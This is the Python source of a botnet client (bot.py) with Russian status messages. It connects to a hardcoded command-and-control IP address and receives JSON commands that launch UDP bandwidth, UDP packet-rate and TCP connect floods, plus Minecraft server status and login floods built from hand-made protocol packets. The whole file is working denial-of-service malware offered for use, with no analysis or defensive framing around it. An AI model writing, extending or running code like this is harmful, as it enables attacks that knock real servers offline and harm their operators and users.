# bot.py
import socket
import threading
import time
import json
import random
import string
import struct

C2_IP = '131.163.80.146'
C2_PORT = 9999

def pack_varint(data):
    ordinal = b''
    while data != 0:
        byte = data & 0x7F
        data >>= 7
        ordinal += struct.pack('B', byte | (0x80 if data > 0 else 0))
    return ordinal

def pack_string(data):
    encoded = data.encode('utf-8')
    return pack_varint(len(encoded)) + encoded

def generate_random_string(length=10):
    return ''.join(random.choice(string.ascii_letters + string.digits) for _ in range(length))

def udp_flood(ip, port, duration):
    end_time = time.time() + duration
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    print(f"[*] UDP Flood (Bandwidth) на {ip}:{port} на {duration} секунд.")
    while time.time() < end_time:
        try:
            payload = random.randbytes(random.randint(512, 1024))
            sock.sendto(payload, (ip, port))
        except Exception:
            pass
    print("[*] UDP Flood (Bandwidth) завершен.")

def pps_flood(ip, port, duration):
    end_time = time.time() + duration
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    payload = random.randbytes(1)
    print(f"[*] UDP-PPS Flood на {ip}:{port} на {duration} секунд.")
    while time.time() < end_time:
        try:
            sock.sendto(payload, (ip, port))
        except Exception:
            pass
    print("[*] UDP-PPS Flood завершен.")

def attack_tcp(ip, port, secs, size):
    data = random._urandom(size)
    while time.time() < secs:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        try:
            s.connect((ip, port))
            s.send(data)
            s.close()
        except:
            pass
    print("[*] TCP Connect Flood завершен.")

def minecraft_motd_flood(ip, port, duration):
    end_time = time.time() + duration
    protocol_version = 754
    print(f"[*] Minecraft MOTD Flood на {ip}:{port} на {duration} секунд.")
    
    handshake_data = (pack_varint(0x00) + pack_varint(protocol_version) + pack_string(ip) + struct.pack('>H', port) + pack_varint(1))
    full_handshake_packet = pack_varint(len(handshake_data)) + handshake_data
    status_request_data = pack_varint(0x00)
    full_status_packet = pack_varint(len(status_request_data)) + status_request_data

    while time.time() < end_time:
        try:
            with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as sock:
                sock.settimeout(1.5)
                sock.connect((ip, port))
                sock.sendall(full_handshake_packet)
                sock.sendall(full_status_packet)
        except Exception:
            pass
    print("[*] Minecraft MOTD Flood завершен.")

def minecraft_join_flood(ip, port, duration):
    end_time = time.time() + duration
    protocol_version = 754
    print(f"[*] Minecraft Join Flood на {ip}:{port} на {duration} секунд.")
    
    handshake_data = (pack_varint(0x00) + pack_varint(protocol_version) + pack_string(ip) + struct.pack('>H', port) + pack_varint(2))
    full_handshake_packet = pack_varint(len(handshake_data)) + handshake_data

    while time.time() < end_time:
        try:
            with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as sock:
                sock.settimeout(1.5)
                sock.connect((ip, port))
                sock.sendall(full_handshake_packet)
                username = generate_random_string(random.randint(8, 16))
                login_start_data = pack_varint(0x00) + pack_string(username)
                sock.sendall(pack_varint(len(login_start_data)) + login_start_data)
        except Exception:
            pass
    print("[*] Minecraft Join Flood завершен.")

ATTACK_METHODS = {
    "udp": udp_flood,
    "pps": pps_flood,
    "tcp": attack_tcp,
    "mc-motd": minecraft_motd_flood,
    "mc-join": minecraft_join_flood,
}

def handle_command(cmd):
    try:
        method = cmd.get('method')
        ip = cmd.get('ip')
        port = int(cmd.get('port', 80))
        duration = int(cmd.get('time', 60))

        attack_func = ATTACK_METHODS.get(method)
        if attack_func:
            threading.Thread(target=attack_func, args=(ip, port, duration), daemon=True).start()
        else:
            print(f"[!] Неизвестный метод атаки: {method}")
    except Exception as e:
        print(f"[!] Ошибка при выполнении команды: {e}")

def main():
    while True:
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.connect((C2_IP, C2_PORT))
            print("[*] Подключен к C2 серверу.")
            buffer = ""
            while True:
                data = s.recv(4096).decode('utf-8', errors='ignore')
                if not data: break
                buffer += data
                while '}' in buffer:
                    try:
                        end_index = buffer.find('}') + 1
                        cmd_str = buffer[:end_index]
                        buffer = buffer[end_index:]
                        cmd = json.loads(cmd_str)
                        print(f"[*] Получена команда: {cmd}")
                        handle_command(cmd)
                    except Exception: pass
            print("[-] Соединение с C2 разорвано. Переподключение...")
            s.close()
        except Exception:
            print("[-] Не удалось подключиться к C2. Повторная попытка через 5 секунд...")
            time.sleep(5)

if __name__ == '__main__':
    main()
